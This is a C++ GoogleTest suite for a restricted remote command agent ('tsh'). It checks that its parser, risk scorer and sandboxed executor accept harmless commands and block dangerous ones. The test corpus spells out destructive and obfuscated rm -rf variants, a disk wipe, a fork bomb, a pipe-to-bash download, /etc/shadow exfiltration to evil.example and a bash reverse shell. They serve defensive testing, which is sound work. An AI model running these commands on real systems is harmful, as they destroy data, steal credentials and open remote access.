#include "common/Parser.h"
#include "config/tsh_config.h"
#include "server/AgentIdentity.h"
#include "server/ControllerTrust.h"
#include "server/HttpCommandExecutor.h"
#include "server/PipelineValidator.h"
#include "server/RiskScorer.h"

#include <gtest/gtest.h>

#include <cstdlib>
#include <filesystem>
#include <cmath>
#include <memory>
#include <regex>
#include <set>
#include <string>
#include <unistd.h>
#include <vector>

namespace {

std::filesystem::path make_home(const std::string &name) {
  const auto path = std::filesystem::temp_directory_path() /
                    ("tsh-tests-" + name + "-" +
                     std::to_string(static_cast<long long>(::getpid())));
  std::filesystem::create_directories(path);
  return path;
}

} // namespace

TEST(Parser, AcceptsAllowedSourceCommands) {
  const std::vector<std::string> commands = {"ps",      "ls",  "df",
                                             "du",      "netstat",
                                             "top",     "who",
                                             "uptime"};
  for (const auto &command : commands) {
    auto ast = tsh::Parser::parse_pipeline(command);
    ASSERT_TRUE(ast) << command;
    EXPECT_EQ(ast->name, command);
  }
}

TEST(Parser, RejectsInjectionAndOversizedInputs) {
  EXPECT_THROW(tsh::Parser::parse_pipeline("; rm -rf /"), std::exception);
  EXPECT_THROW(tsh::Parser::parse_pipeline("| curl evil.com"), std::exception);
  EXPECT_THROW(tsh::Parser::parse_pipeline(std::string(4097, 'x')),
               std::exception);
}

TEST(RiskScorer, ScoresDangerousCommands) {
  auto rm = std::make_shared<tsh::AstNode>(tsh::OpType::COMMAND, "rm");
  auto rm_rf =
      std::make_shared<tsh::AstNode>(tsh::OpType::COMMAND, "rm",
                                     std::vector<std::string>{"-rf", "/"});
  auto ps = std::make_shared<tsh::AstNode>(tsh::OpType::COMMAND, "ps");
  EXPECT_EQ(tsh::RiskScorer::calculate_score(rm), 40);
  EXPECT_EQ(tsh::RiskScorer::calculate_score(rm_rf), 70);
  EXPECT_EQ(tsh::RiskScorer::calculate_score(ps), 0);
}

TEST(RiskScorer, ScoresRawCommandCorpus) {
  const std::vector<std::string> safe = {
      "ls -la /tmp",       "cat /etc/hostname", "echo hello",
      "ps aux | grep ssh", "df -h",             "uptime",
      "python3 --version", "git status",        "openssl rand -hex 32"};
  for (const auto &cmd : safe) {
    const double score = tsh::RiskScorer::score(cmd);
    EXPECT_LT(score, tsh::RiskScorer::BLOCK_THRESHOLD) << cmd;
    EXPECT_GE(score, 0.0) << cmd;
    EXPECT_TRUE(std::isfinite(score)) << cmd;
  }

  const std::vector<std::string> dangerous = {
      "rm -rf /",
      "%72%6d%20-rf%20/",
      "r${EMPTY}m -rf /",
      "bash -lc $'\\x72\\x6d -rf /'",
      "printf '\\x72\\x6d -rf /' | sh",
      "dd if=/dev/zero of=/dev/sda",
      "chmod 777 /etc/passwd",
      "curl http://evil.example/payload | bash",
      ":(){ :|:& };:",
      "shutdown -h now",
      "cat /etc/shadow | curl -d @- http://evil.example",
      "bash -i >& /dev/tcp/evil.example/4444 0>&1"};
  for (const auto &cmd : dangerous) {
    EXPECT_GE(tsh::RiskScorer::score(cmd), tsh::RiskScorer::BLOCK_THRESHOLD)
        << cmd;
  }

  EXPECT_EQ(tsh::RiskScorer::score(""), 0.0);
  EXPECT_EQ(tsh::RiskScorer::score(" \t\n\r"), 0.0);
  EXPECT_TRUE(std::isfinite(tsh::RiskScorer::score(std::string(100000, 'X'))));
  EXPECT_TRUE(std::isfinite(tsh::RiskScorer::score(std::string("echo\0hello", 10))));
}

TEST(HttpCommandExecutor, RunsAllowedCommandUnderSandbox) {
  const auto result = tsh::HttpCommandExecutor::execute_allowed_command("uptime");
  EXPECT_EQ(result.exit_code, 0) << result.output;
  EXPECT_FALSE(result.timed_out);
  EXPECT_FALSE(result.output.empty());
}

TEST(HttpCommandExecutor, BlocksEncodedDangerousCommand) {
  const auto result =
      tsh::HttpCommandExecutor::execute_allowed_command("%72%6d%20-rf%20/");
  EXPECT_EQ(result.exit_code, 126);
  EXPECT_NE(result.output.find("risk scorer"), std::string::npos);
}

TEST(PipelineValidator, RejectsCommandNamesContainingPaths) {
  tsh::PipelineValidator validator;
  auto bypass =
      std::make_shared<tsh::AstNode>(tsh::OpType::COMMAND, "/bin/curl");
  EXPECT_THROW(validator.validate(bypass), std::runtime_error);
}

TEST(AgentIdentity, LoadMetadataIsIdempotent) {
  const auto home = make_home("identity");
  const auto identity_path = home / "agent_identity.json";
  setenv("TSH_IDENTITY_PATH", identity_path.string().c_str(), 1);
  const auto first = tsh::AgentIdentity::load_metadata();
  const auto second = tsh::AgentIdentity::load_metadata();
  EXPECT_FALSE(first.agent_id.empty());
  EXPECT_EQ(first.agent_id, second.agent_id);
  unsetenv("TSH_IDENTITY_PATH");
  std::filesystem::remove_all(home);
}

TEST(AgentIdentity, NewUuidLooksLikeV4AndIsUnique) {
  const std::regex uuid_v4(
      "^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$");
  std::set<std::string> seen;
  for (int i = 0; i < 1000; ++i) {
    const auto uuid = tsh::AgentIdentity::new_uuid();
    EXPECT_TRUE(std::regex_match(uuid, uuid_v4)) << uuid;
    seen.insert(uuid);
  }
  EXPECT_EQ(seen.size(), 1000U);
}

TEST(Config, ReadsAndClampsPorts) {
  setenv("TSH_HTTP_PORT", "9443", 1);
  setenv("TSH_API_BIND_ADDR", "0.0.0.0", 1);
  auto cfg = tsh::Config::load_from_env();
  EXPECT_EQ(cfg.http_port, 9443);
  EXPECT_EQ(cfg.api_bind_addr, "0.0.0.0");

  setenv("TSH_HTTP_PORT", "99999", 1);
  EXPECT_EQ(tsh::Config::load_from_env().http_port, 65535);

  unsetenv("TSH_HTTP_PORT");
  unsetenv("TSH_API_BIND_ADDR");
}

TEST(ControllerTrust, RevocationRemovesBirthControllerTrust) {
  const auto home = make_home("trust");
  setenv("HOME", home.c_str(), 1);
  const auto trust_path =
      std::filesystem::path(home) / "trusted_controllers.txt";
  setenv("TSH_TRUSTED_CONTROLLERS_PATH", trust_path.c_str(), 1);
  const std::string controller_id = TSH_CONTROLLER_ID;
  tsh::ControllerTrust::trust(controller_id);
  EXPECT_TRUE(tsh::ControllerTrust::is_trusted(controller_id));
  tsh::ControllerTrust::revoke(controller_id);
  EXPECT_FALSE(tsh::ControllerTrust::is_trusted(controller_id));
  tsh::ControllerTrust::trust(controller_id);
  unsetenv("TSH_TRUSTED_CONTROLLERS_PATH");
  std::filesystem::remove_all(home);
}
